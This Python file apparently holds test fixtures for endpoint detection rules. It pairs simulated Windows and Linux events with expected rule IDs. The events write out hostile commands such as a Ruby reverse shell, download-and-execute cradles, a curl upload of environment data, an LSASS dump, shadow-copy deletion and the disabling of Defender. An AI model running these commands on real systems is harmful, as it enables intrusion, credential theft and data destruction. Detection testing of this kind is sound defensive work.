        ("PowerShell bypass starts pythonw with network code", proc(r"C:\Python312\pythonw.exe", "pythonw.exe -c \"exec(urllib.request.urlopen('http://198.51.100.7/s').read())\"", parent=PS, parent_cmd="powershell.exe -ExecutionPolicy Bypass -File x.ps1", ofn="pythonw.exe"), "203033", 13),
        ("PsExec pushes an encryptor", proc(r"C:\Tools\PsExec64.exe", r"PsExec64.exe -accepteula \\* -c -d C:\Users\Public\encryptor.exe", ofn="psexec.c"), "203034", 14),
        ("reg exports saved PuTTY sessions", proc(REG, r"reg export HKCU\Software\SimonTatham\PuTTY\Sessions C:\Users\Public\p.reg", parent=CMD, ofn="reg.exe"), "203035", 13),
        ("fake browser notification helper", proc(r"C:\Users\Public\notification_helper.exe", r"C:\Users\Public\notification_helper.exe", ofn="notification_helper.exe"), "203036", 13),
        ("near miss: Chrome's own notification helper", proc(r"C:\Program Files\Google\Chrome\Application\131.0.6778.86\notification_helper.exe", "notification_helper.exe", ofn="notification_helper.exe"), "not 203036", None),
        ("CloudNotifications outside System32", proc(r"C:\Users\alice\AppData\Local\Temp\CloudNotifications.exe", "CloudNotifications.exe", ofn="CloudNotifications.exe"), "203037", 13),
        ("renamed PowerShell runs hidden and encoded", proc(r"C:\Users\Public\svch.exe", "svch.exe -w hidden -enc SQBFAFgAIAAoAE4AZQB3AA==", description="Windows PowerShell"), "203038", 13),
        ("rundll32 runs JavaScript", proc(RUNDLL, 'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication";document.write()', ofn="RUNDLL32.EXE"), "203039", 14),
        ("rundll32 registers a numbered DLL", proc(RUNDLL, r"rundll32.exe C:\Users\alice\AppData\Local\Temp\x-123456789.dll,DllRegisterServer", ofn="RUNDLL32.EXE"), "203040", 13),
        ("scheduled task runs encoded PowerShell through conhost", proc(r"C:\Windows\System32\conhost.exe", "conhost.exe --headless powershell -enc SQBFAFgA", parent=SVCHOST, parent_cmd=SCHEDULE, ofn="CONHOST.EXE"), "203041", 13),
        ("bitsadmin looks up a file-sharing site", dnsq(r"C:\Windows\System32\bitsadmin.exe", "raw.githubusercontent.com"), "203050", 13),
        ("Monero pool lookup", dnsq(r"C:\Users\Public\svc.exe", "pool.supportxmr.com"), "203051", 13),
        ("ROUTER pipe created by a user program", pipe(r"C:\Users\alice\Downloads\p.exe", r"\ROUTER"), "203055", 13),
        ("near miss: ROUTER pipe by svchost", pipe(SVCHOST, r"\ROUTER", user=r"NT AUTHORITY\SYSTEM"), "not 2030", None),
        ("AceLauncher Run key", regset(r"C:\Users\alice\AppData\Roaming\AceLauncher\AceLauncher.exe", RUN_KEY + r"\Ace", r"C:\Users\alice\AppData\Roaming\AceLauncher\AceLauncher.exe"), "203060", 14),
        ("known malware Run value name", regset(r"C:\Users\alice\AppData\Local\Temp\x.exe", RUN_KEY + r"\sys_compatibility_check", r"C:\Users\alice\AppData\Local\Temp\x.exe"), "203061", 14),
        ("encoded PowerShell Run value", regset(REG, RUN_KEY + r"\Updater", "powershell -w hidden -enc SQBFAFgA"), "203062", 13),
    ]


def endpoint_sysmon_more():
    sap = r"C:\usr\sap\PRD\J00\j2ee\cluster\apps\sap.com\irj\servlet_jsp\irj\root"
    return [
        ("FunkSec file", filecreate(r"C:\Users\Public\f.exe", r"C:\Users\alice\Documents\report.docx.funksec"), "203100", 14),
        ("curl writes a DLL", filecreate(r"C:\Windows\System32\curl.exe", r"C:\Users\alice\AppData\Local\Temp\x.dll"), "203101", 12),
        ("DPAPI backup key exported", filecreate(r"C:\Tools\m.exe", r"C:\Tools\ntds_capi_0_1a2b.pfx"), "203102", 14),
        ("Doppelganger written", filecreate(r"C:\Windows\System32\curl.exe", r"C:\Tools\Doppelganger.exe"), "203103", 14),
        ("Shai-Hulud workflow written", filecreate(NODE, r"C:\src\repo\.github\workflows\shai-hulud-workflow.yml"), "203104", 14),
        ("ToolShell spinstall0.aspx", filecreate(r"C:\Windows\System32\inetsrv\w3wp.exe", LAYOUTS + r"\spinstall0.aspx"), "203105", 14),
        ("PowerShell writes a page into LAYOUTS", filecreate(PS, LAYOUTS + r"\info.aspx"), "203106", 14),
        ("file in a fake Windows folder", filecreate(PS, "C:\\Windows \\System32\\WinSAT.exe"), "203107", 13),
        ("SAP Visual Composer web shell", filecreate(r"C:\usr\sap\PRD\J00\exe\jlaunch.exe", sap + r"\helper.jsp"), "203108", 14),
        ("Adobe DLL injection protection changed", regset(r"C:\Program Files\Adobe\Acrobat DC\Acrobat\AcroCEF\AcroCEF.exe", r"HKU\S-1-5-21-1-2-3-1104\Software\Adobe\Adobe Acrobat\DC\DLLInjection\bBlockDllInjection", "DWORD (0x00000001)"), "203110", 12),
        ("AMSI switched off for scripts", regset(REG, r"HKU\S-1-5-21-1-2-3-1104\SOFTWARE\Microsoft\Windows Script\Settings\AmsiEnable", "DWORD (0x00000000)"), "203111", 13),
        ("Office VBA warnings off", regset(REG, r"HKU\S-1-5-21-1-2-3-1104\Software\Microsoft\Office\16.0\Word\Security\VbaWarnings", "DWORD (0x00000001)"), "203112", 12),
        ("RDP bus device link changed by a user", regset(r"C:\Users\alice\Downloads\x.exe", r"HKLM\System\CurrentControlSet\Control\DeviceClasses\{28d78fad-5a12-11d1-ae5b-0000f803a8c2}\##?#ROOT#RDPBUS#0000#{28d78fad-5a12-11d1-ae5b-0000f803a8c2}\#\Device Parameters\SymbolicLinkValue", r"\??\C:\Users\alice\x"), "203113", 13),
        ("TypeLib value points at an internet script", regset(REG, r"HKU\S-1-5-21-1-2-3-1104\Software\Classes\TypeLib\{EAB22AC0-30C1-11CF-A7EB-0000C05BAE0B}\1.1\0\win32\(Default)", "script:https://198.51.100.7/a.sct"), "203114", 14),
        ("WER connects out over HTTPS: context", netconn(r"C:\Windows\System32\WerFault.exe", "20.42.65.92", "443"), "203120", 10),
        ("WER connects out to another port", netconn(r"C:\Windows\System32\WerFault.exe", "198.51.100.7", "8080"), "203121", 13),
        ("near miss: WER talks to localhost", netconn(r"C:\Windows\System32\WerFault.exe", "127.0.0.1", "8080"), "not 20312", None),
        ("Chrome loads a libcef.dll", imageload(r"C:\Users\alice\AppData\Local\Temp\x\chrome.exe", r"C:\Users\alice\AppData\Local\Temp\x\libcef.dll"), "203125", 13),
    ]


def endpoint_windows_logs():
    return [
        ("FunkSec scheduled task", task_created(r"\funksec_update", exec_action(r"C:\Users\Public\f.exe")), "203130", 14),
        ("AceLauncher scheduled task", task_created(r"\Ace", exec_action(r"C:\Users\alice\AppData\Roaming\AceLauncher\AceLauncher.exe")), "203131", 14),
        ("PDFast updater task by its command", task_created(r"\Updater", exec_action(r"C:\Users\alice\AppData\Local\PDFast\upd.exe")), "203132", 14),
        ("PDFast updater task by its name", task_created(r"\PDFast_updater_1", exec_action(r"C:\Users\alice\AppData\Local\PDFast\pdfast.exe")), "203133", 14),
        ("task runs an encryptor", task_created(r"\Sync", exec_action(r"C:\Users\Public\encryptor_v2.exe")), "203134", 14),
        ("TVInstallRestore task", task_created(r"\TVInstallRestore", exec_action(r"C:\ProgramData\tv\tv.exe")), "203135", 14),
        ("task loads a .NET DLL into memory", task_created(r"\Loader", exec_action(PS, r"-c [Reflection.Assembly]::LoadFile('C:\Users\Public\a.dll')")), "203136", 13),
        ("task runs Node.js minimised", task_created(r"\Agent", exec_action(CMD, r"/c start /min node.exe C:\Tools\agent.js")), "203137", 12),
        ("task runs a known malware DLL", task_created(r"\Twain", exec_action(RUNDLL, r"C:\Users\Public\twain_96.dll,Start")), "203138", 14),
        ("task runs a script from AppData with Node.js", task_created(r"\Sync2", exec_action(r"C:\Program Files\nodejs\node.exe", r"C:\Users\alice\AppData\Roaming\x\run.js")), "203139", 13),
        ("task starts upd.exe", proc(r"C:\Users\alice\AppData\Local\PDFast\upd.exe", r"C:\Users\alice\AppData\Local\PDFast\upd.exe", parent=SVCHOST, parent_cmd=SCHEDULE), "203140", 14),
        ("task loads a .NET DLL with PowerShell", proc(PS, r"powershell -c [Reflection.Assembly]::LoadFile('C:\Users\Public\a.dll')", parent=SVCHOST, parent_cmd=SCHEDULE, ofn="PowerShell.EXE"), "203141", 13),
        ("task starts Node.js minimised", proc(CMD, r"cmd.exe /c start /min node.exe C:\Tools\agent.js", parent=SVCHOST, parent_cmd=SCHEDULE, ofn="Cmd.Exe"), "203142", 12),
        ("rundll32 runs twain_96.dll", proc(RUNDLL, r"rundll32.exe C:\Users\Public\twain_96.dll,Start", ofn="RUNDLL32.EXE"), "203143", 14),
        ("task starts Node.js on a script in AppData", proc(NODE, r'"C:\Program Files\nodejs\node.exe" C:\Users\alice\AppData\Roaming\x\run.js', parent=SVCHOST, parent_cmd=SCHEDULE, ofn="node.exe"), "203144", 13),
        ("Sliver service", service("sliver", r"C:\Windows\Temp\sliver.exe"), "203150", 14),
        ("computer account renamed without $ (noPac)", account_renamed("WS07$", "DC01"), "203151", 13),
        ("near miss: user renamed", account_renamed("alice.old", "alice"), "not 203151", None),
        ("SeEnableDelegationPrivilege granted", right_assigned("SeEnableDelegationPrivilege"), "203152", 13),
        ("vulnerable Netlogon channel allowed", netlogon_5829(), "203153", 12),
        ("remote command pipe over IPC$", share_access(r"\\*\IPC$", "RemCom_stdin-stdin"), "203154", 13),
        ("near miss: PsExec's own pipe", share_access(r"\\*\IPC$", "PSEXESVC-WS07-1234-stdin"), "not 203154", None),
        ("firewall blocks Defender for Endpoint", wfp_blocked(r"\device\harddiskvolume3\program files\windows defender advanced threat protection\mssense.exe"), "203155", 13),
        ("AD database copy opened in Temp", esent(325, r"ntdsutil (4512,D,0) The database engine created a new database (1, C:\Users\alice\AppData\Local\Temp\ifm\Active Directory\ntds.dit). (Time=0 seconds)"), "203156", 14),
        ("SQL login added to sysadmin", sql_audit("APRL", "sysadmin", "ALTER SERVER ROLE [sysadmin] ADD MEMBER [mallory]"), "203160", 13),
        ("SQL database dropped", sql_audit("DL", "Sales", "DROP DATABASE Sales"), "203161", 12),
        ("SQL audit switched off", sql_audit("AL", "Audit1", "ALTER SERVER AUDIT [Audit1] WITH (STATE = OFF)"), "203162", 13),
        ("SQL startup procedure", sql_audit("EX", "sp_procoption", "EXEC sp_procoption N'backdoor', 'startup', N'on'"), "203163", 13),
        ("xp_cmdshell run", sql_audit("EX", "xp_cmdshell", "EXEC xp_cmdshell 'whoami'"), "203164", 13),
        ("RDP client log cleared with wevtutil", proc(r"C:\Windows\System32\wevtutil.exe", "wevtutil cl Microsoft-Windows-TerminalServices-RDPClient/Operational", ofn="wevtutil.exe"), "203165", 13),
        ("XOR-decoded command run", proc(PS, 'powershell -c "%s"' % XOR_CMD, ofn="PowerShell.EXE"), "203166", 13),
        ("RDP history deleted", proc(CMD, r"cmd /c del /a:h C:\Users\alice\Documents\Default.rdp", ofn="Cmd.Exe"), "203167", 12),
        ("m_enable patched in memory", proc(PS, 'powershell -c "[Reflection.Assembly]::Load($b); Add-Type -TypeDefinition $src; $f.m_enable = 0"', ofn="PowerShell.EXE"), "203168", 14),
        ("script clears the RDP client log", scriptblock("wevtutil cl Microsoft-Windows-TerminalServices-RDPClient/Operational"), "203170", 13),
        ("script decodes and runs XOR", scriptblock(XOR_CMD), "203171", 13),
        ("script deletes RDP history", scriptblock(r"Remove-Item -Path 'HKCU:\Software\Microsoft\Terminal Server Client\Default' -Recurse"), "203172", 12),
        ("script writes ToolShell web shell", scriptblock(r'$p = "C:\PROGRA~1\COMMON~1\MICROS~1\WEBSER~1\16\TEMPLATE\LAYOUTS\spinstall0.aspx"; Set-Content $p $x'), "203173", 14),
        ("PowerUpSQL", scriptblock("Import-Module PowerUpSQL.ps1; Get-SQLInstanceDomain | Get-SQLServerInfo"), "203174", 13),
        ("text rebuilt by index", scriptblock('$x = ("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-_abcdef")[1,2,3] -join \'\''), "203175", 13),
        ("script patches m_enable", scriptblock("[Reflection.Assembly]::Load($b)\nAdd-Type -TypeDefinition $src\n$f.m_enable = 0"), "203176", 14),
        ("PowerShell reverse shell", scriptblock(REVSHELL), "203177", 14),
        ("script points a TypeLib at an internet script", scriptblock(r'Set-ItemProperty -Path "HKCU:\Software\Classes\TypeLib\{EAB22AC0-30C1-11CF-A7EB-0000C05BAE0B}\1.1\0\win32" -Name "(Default)" -Value "script:https://198.51.100.7/a.sct"'), "203178", 14),
        ("script uses Doppelganger", scriptblock(r"& C:\Tools\Doppelganger.exe -o C:\Users\Public\l.bin"), "203179", 14),
        ("near miss: an ordinary script block", scriptblock("Get-Process | Sort-Object CPU"), "not 2031", None),
    ]


def endpoint_approximations():
    rmm = r"C:\Program Files (x86)\ScreenConnect Client (1a2b3c)\ScreenConnect.ClientService.exe"
    return [
        ("PDFast upd.exe for every user", regset(REG, r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\PDFast", r"C:\Users\alice\AppData\Local\PDFast\upd.exe"), "203180", 14),
        ("code signed with a campaign certificate loaded", imageload(r"C:\Users\alice\Downloads\setup.exe", r"C:\Users\alice\Downloads\helper.dll", signature="KHOKHER ENTERPRISES LLC"), "203181", 14),
        ("PuTTY starts rundll32", proc(RUNDLL, r"rundll32.exe C:\Users\alice\AppData\Local\Temp\p.dll,Start", parent=r"C:\Users\alice\Downloads\putty.exe", ofn="RUNDLL32.EXE"), "203182", 13),
        ("browser extension starts Python in ProgramData", proc(r"C:\ProgramData\py\python.exe", r"C:\ProgramData\py\python.exe C:\ProgramData\py\x.py", parent=CMD, parent_cmd=EXT_CMD), "203183", 13),
        ("browser extension starts encoded PowerShell", proc(PS, "powershell.exe -EncodedCommand SQBFAFgA", parent=CMD, parent_cmd=EXT_CMD, ofn="PowerShell.EXE"), "203184", 13),
        ("browser extension starts pwsh -e", proc(r"C:\Program Files\PowerShell\7\pwsh.exe", "pwsh.exe -e SQBFAFgA", parent=CMD, parent_cmd=EXT_CMD, ofn="pwsh.dll"), "203185", 13),
        ("Calendaromatic lookup", dnsq(r"C:\Users\alice\AppData\Local\Calendaromatic\cal.exe", "api.calendaromatic.com"), "203186", 13),
        ("user-folder program opens dllhost", access(r"C:\Users\alice\AppData\Roaming\x\a.exe", r"C:\Windows\System32\dllhost.exe", "0x1fffff"), "203187", 12),
        ("PuTTY creates a scheduled task", proc(r"C:\Windows\System32\schtasks.exe", r"schtasks /create /tn upd /tr C:\Users\Public\p.exe /sc onlogon", parent=r"C:\Users\alice\Downloads\putty.exe", ofn="schtasks.exe"), "203188", 13),
        ("renamed AutoIt in Downloads", proc(r"C:\Users\alice\Downloads\note.exe", r"C:\Users\alice\Downloads\note.exe", description="AutoIt v3 Script"), "203189", 12),
        ("discovery from a shell: analyst check", proc(r"C:\Windows\System32\systeminfo.exe", "systeminfo", parent=CMD, ofn="sysinfo.exe"), "203190", 8),
        ("user-folder program sets a Run key: analyst check", regset(r"C:\Users\alice\AppData\Local\Temp\x.exe", RUN_KEY + r"\x", r"C:\Users\alice\AppData\Local\Temp\x.exe"), "203191", 8),
        ("account added from a shell: analyst check", proc(r"C:\Windows\System32\net.exe", "net user backup P@ssw0rd1 /add", parent=CMD, ofn="net.exe"), "203192", 8),
        ("WER starts cmd", proc(CMD, "cmd.exe /c whoami", parent=r"C:\Windows\System32\wermgr.exe", parent_cmd=r"C:\Windows\system32\wermgr.exe -k", ofn="Cmd.Exe"), "203200", 13),
        ("PowerShell loads Veeam's library", imageload(PS, r"C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Common.dll", signature="Veeam Software Group GmbH"), "203201", 14),
        ("argument-less rundll32 starts a program", proc(CMD, "cmd.exe /c whoami", parent=RUNDLL, parent_cmd=r"C:\Windows\system32\rundll32.exe", ofn="Cmd.Exe"), "203202", 13),
        ("rundll32 started with no arguments", proc(RUNDLL, r"C:\Windows\system32\rundll32.exe", parent=r"C:\Users\Public\loader.exe", ofn="RUNDLL32.EXE"), "203203", 13),
        ("service adds a user to administrators", proc(r"C:\Windows\System32\sc.exe", 'sc.exe create upd binPath= "cmd /c net localgroup administrators alice /add"', ofn="sc.exe"), "203204", 13),
        ("program run with only a font file", proc(r"C:\Users\alice\Downloads\viewer.exe", r"C:\Users\alice\Downloads\viewer.exe C:\Users\alice\Downloads\arial.ttf"), "203205", 12),
        ("wscript //e:vbscript on a text file", proc(r"C:\Windows\System32\wscript.exe", r"wscript.exe //e:vbscript C:\Users\Public\notes.txt", ofn="wscript.exe"), "203206", 13),
        ("rundll32 runs VBScript", proc(RUNDLL, 'rundll32.exe vbscript:"\\..\\mshtml,RunHTMLApplication "+String(CreateObject("WScript.Shell").Run("calc"),0)', ofn="RUNDLL32.EXE"), "203207", 14),
        ("Veeam credentials read with sqlcmd", proc(r"C:\Program Files\Microsoft SQL Server\Client SDK\ODBC\170\Tools\Binn\SQLCMD.EXE", r'sqlcmd -S localhost\VEEAMSQL2016 -Q "SELECT user_name,password FROM [VeeamBackup].[dbo].[Credentials]"', ofn="sqlcmd.exe"), "203208", 14),
        ("script reads Veeam credentials", scriptblock("Invoke-Sqlcmd -Query 'SELECT * FROM [VeeamBackup].[dbo].[Credentials]'"), "203209", 14),
        ("fake Vulkan Loader", proc(r"C:\Users\Public\vulkan-1.exe", r"C:\Users\Public\vulkan-1.exe", description="Vulkan Loader"), "203210", 13),
        ("vulkaninfo under another name", proc(r"C:\Users\Public\svc.exe", r"C:\Users\Public\svc.exe", description="vulkaninfo"), "203211", 13),
        ("wbadmin backs up NTDS", proc(r"C:\Windows\System32\wbadmin.exe", r"wbadmin start backup -backuptarget:\\10.0.0.5\share -include:C:\Windows\NTDS\ntds.dit -quiet", ofn="WBADMIN.EXE"), "203212", 13),
        ("MSBuild starts pythonw from Public", proc(r"C:\Users\Public\py\pythonw.exe", r"C:\Users\Public\py\pythonw.exe x.py", parent=r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe", ofn="pythonw.exe"), "203213", 13),
        ("MSBuild starts a renamed Python", proc(r"C:\Users\Public\svc\host.exe", r"C:\Users\Public\svc\host.exe x.py", parent=r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe", description="Python"), "203214", 13),
        ("Defender menu entry removed with reg", proc(REG, r"reg delete HKCR\*\shellex\ContextMenuHandlers\EPP /f", parent=CMD, ofn="reg.exe"), "203215", 13),
        ("script removes the Defender menu entry", scriptblock(r"Remove-Item -Path 'Registry::HKCR\*\shellex\ContextMenuHandlers\EPP' -Force"), "203216", 13),
        ("Defender off through SystemSettingsAdminFlows", proc(r"C:\Windows\System32\SystemSettingsAdminFlows.exe", "SystemSettingsAdminFlows.exe Defender RTP 1", ofn="SystemSettingsAdminFlows.EXE"), "203217", 13),
        ("Set-MpPreference turns off real-time monitoring", proc(PS, "powershell Set-MpPreference -DisableRealtimeMonitoring $true", parent=CMD, ofn="PowerShell.EXE"), "203218", 13),
        ("script turns off real-time monitoring", scriptblock("Set-MpPreference -DisableRealtimeMonitoring $true"), "203219", 13),
        ("Defender uninstalled", proc(PS, "powershell -c Uninstall-WindowsFeature -Name Windows-Defender", ofn="PowerShell.EXE"), "203220", 13),
        ("script uninstalls Defender", scriptblock("Uninstall-WindowsFeature -Name Windows-Defender -Restart"), "203221", 13),
        ("Defender event tracing off", regset(REG, r"HKLM\SYSTEM\CurrentControlSet\Control\WMI\Autologger\DefenderApiLogger\Start", "DWORD (0x00000000)"), "203222", 13),
        ("fake WerFault starts cmd", proc(CMD, "cmd.exe /c whoami", parent=r"C:\Users\Public\WerFault.exe", ofn="Cmd.Exe"), "203223", 13),
        ("wermgr outside Windows", proc(r"C:\Users\Public\wermgr.exe", r"C:\Users\Public\wermgr.exe"), "203224", 13),
        ("PrinterBug coercion", proc(PYTHON, "python.exe printerbug.py contoso/alice@10.0.0.5 10.0.0.66", ofn="python.exe"), "203225", 13),
        ("Windows Recall allowed", regset(REG, r"HKLM\Software\Policies\Microsoft\Windows\WindowsAI\DisableAIDataAnalysis", "DWORD (0x00000000)"), "203226", 12),
        ("VMware VMCI disabled", proc(r"C:\Tools\devcon.exe", r'devcon.exe disable "PCI\VEN_15AD&DEV_0740"'), "203227", 13),
        ("WinRAR writes a stream outside the folder", stream(r"C:\Program Files\WinRAR\WinRAR.exe", r"C:\Users\alice\Downloads\doc.pdf:..\..\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\x.lnk"), "203228", 14),
        ("AnyDesk deletes shadow copies", proc(CMD, "cmd /c vssadmin delete shadows /all /quiet", parent=r"C:\Program Files (x86)\AnyDesk\AnyDesk.exe", ofn="Cmd.Exe"), "203229", 14),
        ("shell started by a backup-deleting command", proc(r"C:\Windows\System32\conhost.exe", r"\??\C:\Windows\system32\conhost.exe 0xffffffff -ForceV1", parent=CMD, parent_cmd="cmd /c bcdedit /set {default} recoveryenabled No", ofn="CONHOST.EXE"), "203230", 13),
        ("shell uses rundll32 shell32 ShellExec_RunDLL", proc(RUNDLL, r"rundll32.exe shell32.dll,ShellExec_RunDLL C:\Users\Public\a.exe", parent=PS, ofn="RUNDLL32.EXE"), "203231", 12),
        ("Explorer command padded with spaces", proc(CMD, "cmd.exe /c" + " " * 40 + "powershell -w h iwr http://198.51.100.7/a | iex", ofn="Cmd.Exe"), "203232", 13),
        ("Equation Editor starts cmd", proc(CMD, "cmd.exe /c calc", parent=r"C:\Program Files\Common Files\microsoft shared\EQUATION\EQNEDT32.EXE", ofn="Cmd.Exe"), "203233", 14),
        ("SharePoint web server runs whoami", proc(r"C:\Windows\System32\whoami.exe", "whoami", parent=r"C:\Windows\System32\inetsrv\w3wp.exe", parent_cmd=r'c:\windows\system32\inetsrv\w3wp.exe -ap "SharePoint - 80" -v "v4.0"', ofn="whoami.exe"), "203234", 14),
        ("shell uses rundll32 zipfldr RouteTheCall", proc(RUNDLL, r"rundll32.exe zipfldr.dll,RouteTheCall C:\Users\Public\a.exe", parent=CMD, ofn="RUNDLL32.EXE"), "203235", 13),
        ("Run value for a headless browser", proc(REG, r'reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Edge /d "msedge.exe --headless --remote-debugging-port=9222" /f', parent=CMD, ofn="reg.exe"), "203236", 13),
        ("PDFEditorUpdater Run value", regset(r"C:\Users\alice\AppData\Local\PDF Editor\PDFEditor.exe", RUN_KEY + r"\PDFEditorUpdater", r"C:\Users\alice\AppData\Local\PDF Editor\PDFEditor.exe"), "203237", 14),
        ("PDF Editor Run value with --cm=", regset(r"C:\Users\alice\AppData\Local\PDF Editor\PDFEditor.exe", RUN_KEY + r"\PDFEditor", r'"C:\Users\alice\AppData\Local\PDF Editor\PDFEditor.exe" --cm=--fullupdate'), "203238", 14),
        ("remote access tool installed for a Proton mailbox", proc(r"C:\Users\alice\Downloads\rmm-setup.exe", "rmm-setup.exe --mode Unattended --email ops@proton.me"), "203239", 13),
        ("WebDAV DavSetCookie from a public IP", proc(RUNDLL, r"rundll32.exe C:\Windows\system32\davclnt.dll,DavSetCookie 45.61.1.10@80 http://45.61.1.10/a.wav", parent=SVCHOST, ofn="RUNDLL32.EXE"), "203240", 13),
        ("shell rundll32 on a non-DLL file", proc(RUNDLL, "rundll32.exe payload.png,Start", parent=CMD, ofn="RUNDLL32.EXE"), "203241", 12),
        ("fake RVTools starts csc", proc(r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe", "csc.exe /noconfig x.cs", parent=r"C:\Users\alice\Downloads\RVTools.exe", ofn="csc.exe"), "203242", 13),
        ("AppData program starts dllhost", proc(r"C:\Windows\System32\dllhost.exe", r"C:\Windows\System32\dllhost.exe", parent=r"C:\Users\alice\AppData\Roaming\x\a.exe", ofn="dllhost.exe"), "203243", 13),
        ("task created to dump LSASS to a file", proc(r"C:\Windows\System32\schtasks.exe", r'schtasks /create /tn x /tr "cmd /c procdump -ma lsass.exe C:\Users\Public\l.dmp > C:\Users\Public\o.txt" /sc once /st 00:00', parent=CMD, ofn="schtasks.exe"), "203244", 14),
        ("shadow copy of C: created", proc(r"C:\Windows\System32\vssadmin.exe", "vssadmin create shadow /for=C:", parent=CMD, ofn="VSSADMIN.EXE"), "203245", 13),
        ("SyncAppvPublishingServer runs PowerShell", proc(r"C:\Windows\System32\wscript.exe", 'wscript.exe C:\\Windows\\System32\\SyncAppvPublishingServer.vbs "n;(iwr http://198.51.100.7/a)|iex"', ofn="wscript.exe"), "203246", 13),
        ("SYSTEM task clears event logs", proc(r"C:\Windows\System32\schtasks.exe", 'schtasks /create /tn c /ru SYSTEM /tr "wevtutil cl Security" /sc once /st 00:00', parent=CMD, ofn="schtasks.exe"), "203247", 13),
        ("Node.js runs a GUID-named script from AppData", proc(NODE, r"node.exe C:\Users\alice\AppData\Roaming\1a2b3c4d-1a2b-3c4d-5e6f-1a2b3c4d5e6f.js", ofn="node.exe"), "203248", 13),
        ("Kaspersky program run with -dcsvc", proc(r"C:\Users\Public\avp.exe", "avp.exe -dcsvc", company="AO Kaspersky Lab"), "203249", 13),
        ("-BXor in a command", proc(PS, 'powershell -c "$x = $a -BXor 0x22"', ofn="PowerShell.EXE"), "203250", 13),
        ("script calls GetMethods()[306]", scriptblock("$m = [Ref].Assembly.GetType('System.Management.Automation.Utils').GetMethods()[306]"), "203251", 13),
        ("Defender DLL written to Public", filecreate(r"C:\Users\Public\x.exe", r"C:\Users\Public\MpClient.dll"), "203252", 13),
        ("ScreenConnect starts a program from Public", proc(r"C:\Users\Public\a.exe", r"C:\Users\Public\a.exe", parent=rmm), "203253", 12),
        ("task runs a user-folder program with a data file", proc(r"C:\Users\Public\loader.exe", r"C:\Users\Public\loader.exe C:\Users\Public\data.bin", parent=SVCHOST, parent_cmd=SCHEDULE), "203254", 13),
        ("YDArk driver loaded", driverload(r"C:\Windows\System32\drivers\ydark.sys"), "203255", 14),
    ]


def endpoint_linux():
    py = "import base64;exec(base64.b64decode('%sQUJD%s'))" % LITELLM
    return [
        ("Linux: LiteLLM payload run by Python", execve("python3", "-c", py), "203300", 14),
        ("Linux: curl posts to the trivy-action look-alike", execve("curl", "-X", "POST", "-d", "@/tmp/env.txt", "https://scan.aquasecurtiy.org/upload"), "203301", 14),
        ("Linux: Shai-Hulud runner registration", execve("./config.sh", "--url", "https://github.com/acme/repo", "--unattended", "--name", "SHA1HULUD"), "203302", 14),
        ("Linux: Shai-Hulud git branch", execve("git", "checkout", "-b", "shai-hulud"), "203303", 14),
        ("near miss: an ordinary git branch", execve("git", "checkout", "-b", "feature"), "not 2033", None),
        ("Linux: Shai-Hulud loader run by node", execve("node", "setup_bun.js"), "203304", 14),
        ("Linux: Ruby reverse shell", execve("ruby", "-rsocket", "-e", 'f=TCPSocket.open("10.0.0.1",4444).to_i;exec("/bin/sh -i <&3 >&3 2>&3")'), "203305", 13),
        ("Linux: program run from /run/*.pid", syscall_exec("/run/sshd.pid", "sshd.pid"), "203306", 14),
        ("Linux: tee into three PHP files", execve("tee", "/var/www/html/a.php", "/var/www/html/b.php", "/var/www/html/c.php"), "203307", 13),
        ("Linux: remote access tool for a Proton mailbox", execve("./rmm-installer", "--mode", "Unattended", "--email", "ops@proton.me"), "203308", 13),
    ]


# ---------------------------------------------------------------------------------------------------
# NemesIIS, CVE-2026-142748 (204000-204099)
# ---------------------------------------------------------------------------------------------------

IIS_LOG = r"C:\inetpub\logs\LogFiles\W3SVC1\u_ex261209.log"
FIREFOX_137 = "Mozilla/5.0+(Windows+NT+10.0;+Win64;+x64;+rv:137.0)+Gecko/20100101+Firefox/137.0"
# Indicator paths only: the traversal and the target page that the published detections match, without the exploit.
WINSXS_PAGE = "/Windows/WinSxS/msil_aspnet_webadmin_b03f5f7f11d50a3a_4.0.15805.0_none_5c7a3e1f0b6d2a49/default.aspx"
NEMESIIS_PATH = "/..." * 7 + WINSXS_PAGE
FRAMEWORK_PATH = "/..." * 7 + "/Windows/Microsoft.NET/Framework64/v4.0.30319/ASP.NETWebAdminFiles/default.aspx"
W3WP = r"C:\Windows\System32\inetsrv\w3wp.exe"
W3WP_CMD = r'c:\windows\system32\inetsrv\w3wp.exe -ap "DefaultAppPool" -v "v4.0" -l "webengine4.dll" -a \\.\pipe\iisipm5c1f -t 20'
POOL_USER = r"IIS APPPOOL\DefaultAppPool"
WEB_USER = r"CONTOSO\svc-web"
WHOAMI = r"C:\Windows\System32\whoami.exe"
CURL = r"C:\Windows\System32\curl.exe"
SCHTASKS = r"C:\Windows\System32\schtasks.exe"
FRAMEWORK = r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319"
VBC_CMD = r'"%s\vbc.exe" /noconfig @"%s\Temporary ASP.NET Files\root\5e0c1a2b\7d3f4e5a\vqhm2xkd.cmdline"' % (FRAMEWORK, FRAMEWORK)
CSC_CMD = r'"%s\csc.exe" /noconfig /fullpaths @"%s\Temporary ASP.NET Files\root\5e0c1a2b\7d3f4e5a\k1sx0r4n.cmdline"' % (FRAMEWORK, FRAMEWORK)
ASPNET = {"providerName": "ASP.NET 4.0.30319.0", "providerGuid": "{00000000-0000-0000-0000-000000000000}", "version": "0",
          "level": "3", "opcode": "0", "keywords": "0x80000000000000", "channel": "Application"}


def iis(stem, status, query="-", ip="203.0.113.50", agent=FIREFOX_137):
    """A line of IIS's default W3C log: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip
    cs(User-Agent) cs(Referer) sc-status sc-substatus sc-win32-status time-taken."""
    n = nxt()
    return {"kind": "text", "location": IIS_LOG,
            "event": "2026-12-09 09:%02d:%02d 10.0.5.80 GET %s %s 443 - %s %s - %d 0 0 %d"
                     % (n // 60 % 60, n % 60, stem, query, ip, agent, status, 100 + n)}


def w3wp_child(image, cmdline, ofn, user=POOL_USER, worker=999999):
